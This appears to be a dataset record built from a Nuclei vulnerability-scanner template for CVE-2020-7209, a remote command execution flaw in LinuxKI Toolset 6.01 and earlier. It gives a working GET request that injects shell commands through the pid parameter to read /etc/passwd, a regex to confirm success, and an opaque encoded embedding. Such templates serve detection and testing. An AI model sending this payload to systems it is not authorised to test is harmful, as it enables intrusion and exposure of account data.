# Slot: afaecab755fff91c
## Domain
security/nuclei/critical

## Invariant
LinuxKI Toolset <= 6.01 - Remote Command Execution

## Context
tags: cve, cve2020, rce, packetstorm, hp, vkev, vuln
cwe: 
provenance: nuclei-templates/http/cves/2020/CVE-2020-7209.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/linuxki/experimental/vis/kivis.php?type=kitrace&pid=0;echo%20START;cat%20/etc/passwd;echo%20END;']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or

## Embedding
7OgA6xv2BRT0BAz5EAL/AfwSAf4KA/7y+xP58/jODPMC+QoL+/H7ExMJ4QP97Q31FAX++PP6Dd8aCPn2+APNEgcFAvYLAvAG/hb9/usDBunq/wT5BBP+JCD5+fkcAuQKHAD0f/b56fIh/ejwAQQBBQ3oFecAD/YGB/8N9xgHDB0ABgkKAAAFAwLqDvj0CP7x/RD4EvzuDhjzCAIOGA0KAfvy+jP34AEQAOjz8BHs9v/9F/gN+AkHAgcD9gj/DOz1/AgOAPnwCfYqFwD+zunk+AUI8wkNA9EH9xceBPIT+o8CA/b69AX1AvscDPja9gUP8PoOBOrm9BH+KwQR6hIHC9P+CgUbBQzuCAbbEfP/+Rv4/Aj/9wL3+/f/Cwr57OwgAw/4H+z3JAUHDQjwAgoB/voN+vQFAPwa6/L59f0RCqP//QH+BBDf1f8MFvUEBRQb6wP09xEw+QH88A0KBvAD/v4IEwUEDPf1FBP3AvD97BLyBPn3AhsQCOzxEBXoHhDy

## Metadata
- source: marked
- severity: critical
